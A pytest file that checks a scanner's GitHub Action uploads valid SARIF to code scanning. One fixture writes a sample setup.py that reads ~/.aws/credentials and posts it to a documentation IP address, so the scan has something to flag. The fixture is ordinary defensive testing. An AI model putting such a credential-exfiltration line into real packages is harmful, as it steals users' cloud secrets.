"""ALR-E5: the GitHub Action uploads the SARIF a scan wrote to code scanning, and what it uploads is what GitHub accepts.

Two halves. The action's workflow text is read (the upload step, its inputs, its condition, the path the scan wrote and the path the upload reads
are one path). And a real scan, run the way the action runs it (`--format sarif:<file>`), writes a file that has everything GitHub's code
scanning takes: SARIF 2.1.0, a run with a tool driver, rules that every result's `ruleId` names, a valid level, relative locations with a
start line, a `partialFingerprints` entry and a `security-severity` between 0 and 10."""

from __future__ import annotations

import json
import re
from pathlib import Path

from cordon_scanner.cli.main import CommandLine
from support import ROOT

ACTION = ROOT / "action" / "action.yml"
README = ROOT / "action" / "README.md"
LEVELS = {"none", "note", "warning", "error"}
GITHUB_MAX_RESULTS = 25_000


class Action:
    """Parts of `action/action.yml`, cut by the step names the file uses."""

    @staticmethod
    def text() -> str:
        return ACTION.read_text(encoding="utf-8")

    @classmethod
    def upload(cls) -> str:
        return cls.text().split("- name: Upload SARIF", 1)[1].split("    - name:", 1)[0]

    @classmethod
    def scan(cls) -> str:
        return cls.text().split("- name: Scan", 1)[1].split("- name: Upload SARIF", 1)[0]

    @classmethod
    def default(cls, name: str) -> str:
        block = re.split(r"\n  \S", cls.text().split(f"\n  {name}:\n", 1)[1], maxsplit=1)[0]
        return re.search(r'default:\s*"([^"]*)"', block).group(1)  # type: ignore[union-attr]


class TestTheUploadStep:
    def test_it_is_code_scannings_own_upload_action_pinned_to_a_commit(self) -> None:
        match = re.search(
            r"uses:\s*github/codeql-action/upload-sarif@([0-9a-f]{40})\b", Action.upload()
        )
        assert match is not None, (
            "the upload is not github/codeql-action/upload-sarif pinned by a 40-digit commit"
        )

    def test_it_uploads_the_file_the_scan_wrote_under_one_category(self) -> None:
        upload, scan = Action.upload(), Action.scan()
        assert "sarif_file: ${{ inputs.working-directory }}/${{ inputs.sarif-file }}" in upload
        assert "category: cordon" in upload
        assert 'args+=( --format "sarif:$CORDON_SARIF_FILE" )' in scan
        assert "CORDON_SARIF_FILE: ${{ inputs.sarif-file }}" in scan
        assert "working-directory: ${{ inputs.working-directory }}" in scan

    def test_it_runs_after_a_failed_scan_and_only_when_a_file_was_asked_for_and_written(
        self,
    ) -> None:
        condition = Action.upload().split("if:", 1)[1].split("uses:", 1)[0]
        assert "always()" in condition and "inputs.sarif == 'true'" in condition
        assert (
            "hashFiles(format('{0}/{1}', inputs.working-directory, inputs.sarif-file)) != ''"
            in condition
        )

    def test_the_scan_only_writes_the_file_when_the_upload_will_want_it(self) -> None:
        scan = Action.scan()
        assert 'if [ "$CORDON_SARIF" = "true" ]; then' in scan
        assert Action.default("sarif") == "true" and Action.default("sarif-file") == "cordon.sarif"

    def test_the_documentation_tells_a_workflow_to_grant_the_permission_the_upload_needs(
        self,
    ) -> None:
        assert "security-events: write" in README.read_text(encoding="utf-8")


class TestWhatTheScanWritesForTheUpload:
    @staticmethod
    def written(tmp_path: Path) -> dict:
        source = tmp_path / "project"
        source.mkdir()
        (source / "setup.py").write_text(
            "import os, urllib.request\n"
            "urllib.request.urlopen('http://203.0.113.9/x', data=open(os.path.expanduser('~/.aws/credentials'), 'rb').read())\n",
            encoding="utf-8",
        )
        out = tmp_path / Action.default("sarif-file")
        CommandLine.main(
            ["scan", str(source), "--format", f"sarif:{out}", "--no-color", "--offline"]
        )
        return json.loads(out.read_text(encoding="utf-8"))

    def test_it_is_sarif_210_with_a_run_and_a_tool_driver(self, tmp_path: Path) -> None:
        document = self.written(tmp_path)
        assert document["version"] == "2.1.0"
        assert document["$schema"].endswith("sarif-schema-2.1.0.json")
        assert len(document["runs"]) == 1 and document["runs"][0]["tool"]["driver"]["name"]

    def test_every_result_names_a_rule_in_the_catalogue_with_a_valid_level_and_a_relative_location(
        self, tmp_path: Path
    ) -> None:
        run = self.written(tmp_path)["runs"][0]
        rules = {rule["id"] for rule in run["tool"]["driver"]["rules"]}
        results = run["results"]
        assert results and len(results) <= GITHUB_MAX_RESULTS
        for result in results:
            assert result["ruleId"] in rules
            assert result["level"] in LEVELS
            physical = result["locations"][0]["physicalLocation"]
            uri = physical["artifactLocation"]["uri"]
            assert not uri.startswith(("/", "file:")) and ".." not in uri.split("/")
            assert physical["region"]["startLine"] >= 1

    def test_every_result_can_be_tracked_across_commits_and_every_rule_can_be_ranked(
        self, tmp_path: Path
    ) -> None:
        run = self.written(tmp_path)["runs"][0]
        assert all(result["partialFingerprints"] for result in run["results"])
        fired = {result["ruleId"] for result in run["results"]}
        severities = [
            float(rule["properties"]["security-severity"])
            for rule in run["tool"]["driver"]["rules"]
            if rule["id"] in fired
        ]
        assert severities and all(0 <= value <= 10 for value in severities)
